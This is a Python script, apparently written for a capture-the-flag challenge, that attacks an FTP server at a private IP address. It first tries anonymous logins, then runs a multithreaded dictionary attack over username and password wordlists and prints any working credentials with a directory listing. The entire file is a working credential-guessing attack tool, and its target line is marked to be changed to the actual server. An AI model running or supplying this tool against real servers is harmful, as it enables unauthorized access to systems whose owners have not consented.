#!/usr/bin/env python3
"""
FTP Brute Force Script for CTF Challenge
Uses the wordlists generated from log analysis
"""

import ftplib
import socket
import sys
from itertools import product
import time
import threading
from queue import Queue

# Target configuration
TARGET_HOST = "10.124.1.235"  # Change this to the actual FTP server
TARGET_PORT = 21
TIMEOUT = 10
MAX_THREADS = 5

# Load wordlists
def load_wordlist(filename):
    try:
        with open(filename, 'r', encoding='utf-8') as f:
            return [line.strip() for line in f if line.strip() and not line.startswith('#')]
    except FileNotFoundError:
        print(f"[-] Wordlist {filename} not found!")
        return []

def test_ftp_login(host, port, username, password):
    """Test a single FTP login combination"""
    try:
        ftp = ftplib.FTP()
        ftp.timeout = TIMEOUT
        ftp.connect(host, port)
        ftp.login(username, password)
        
        # If we get here, login was successful
        print(f"\n[+] SUCCESS! {username}:{password}")
        
        # Try to list directories
        try:
            files = ftp.nlst()
            print(f"[+] Directory listing:")
            for f in files[:10]:  # Show first 10 files
                print(f"    {f}")
            if len(files) > 10:
                print(f"    ... and {len(files)-10} more files")
        except:
            print("[*] Could not list directory")
        
        ftp.quit()
        return True
        
    except ftplib.error_perm as e:
        # Invalid credentials
        return False
    except Exception as e:
        # Connection error, timeout, etc.
        print(f"[!] Connection error for {username}:{password} - {e}")
        return False

def worker(q, results):
    """Worker thread for testing credentials"""
    while not q.empty():
        try:
            host, port, username, password = q.get(timeout=1)
            if test_ftp_login(host, port, username, password):
                results.append(f"{username}:{password}")
            q.task_done()
        except:
            break

def brute_force_ftp():
    """Main brute force function"""
    print(f"[*] Starting FTP brute force against {TARGET_HOST}:{TARGET_PORT}")
    
    # Load wordlists
    usernames = load_wordlist('ftp_usernames.txt')
    passwords = load_wordlist('ftp_passwords.txt')
    
    if not usernames or not passwords:
        print("[-] No wordlists loaded!")
        return
    
    print(f"[*] Loaded {len(usernames)} usernames and {len(passwords)} passwords")
    print(f"[*] Total combinations: {len(usernames) * len(passwords)}")
    
    # Create queue with all combinations
    q = Queue()
    for username, password in product(usernames, passwords):
        q.put((TARGET_HOST, TARGET_PORT, username, password))
    
    # Results list
    results = []
    
    # Start worker threads
    threads = []
    for i in range(MAX_THREADS):
        t = threading.Thread(target=worker, args=(q, results))
        t.daemon = True
        t.start()
        threads.append(t)
    
    # Monitor progress
    total = len(usernames) * len(passwords)
    while not q.empty():
        remaining = q.qsize()
        progress = ((total - remaining) / total) * 100
        print(f"\r[*] Progress: {progress:.1f}% ({total-remaining}/{total})", end='', flush=True)
        time.sleep(1)
    
    # Wait for all threads to complete
    for t in threads:
        t.join()
    
    print(f"\n[*] Brute force complete!")
    
    if results:
        print(f"[+] Found {len(results)} valid credentials:")
        for cred in results:
            print(f"    {cred}")
    else:
        print("[-] No valid credentials found")

def test_anonymous():
    """Test anonymous FTP access first"""
    print("[*] Testing anonymous FTP access...")
    if test_ftp_login(TARGET_HOST, TARGET_PORT, "anonymous", ""):
        return True
    if test_ftp_login(TARGET_HOST, TARGET_PORT, "anonymous", "anonymous"):
        return True
    if test_ftp_login(TARGET_HOST, TARGET_PORT, "ftp", ""):
        return True
    if test_ftp_login(TARGET_HOST, TARGET_PORT, "ftp", "ftp"):
        return True
    return False

def main():
    print("=== FTP Brute Force Tool ===")
    print(f"Target: {TARGET_HOST}:{TARGET_PORT}")
    
    # Test if FTP service is available
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(TIMEOUT)
        result = sock.connect_ex((TARGET_HOST, TARGET_PORT))
        sock.close()
        
        if result != 0:
            print(f"[-] FTP service not available on {TARGET_HOST}:{TARGET_PORT}")
            return
    except Exception as e:
        print(f"[-] Could not connect to {TARGET_HOST}:{TARGET_PORT} - {e}")
        return
    
    print(f"[+] FTP service detected on {TARGET_HOST}:{TARGET_PORT}")
    
    # Try anonymous first
    if test_anonymous():
        print("[+] Anonymous access successful! No need to brute force.")
        return
    
    # Run brute force
    brute_force_ftp()

if __name__ == "__main__":
    main()
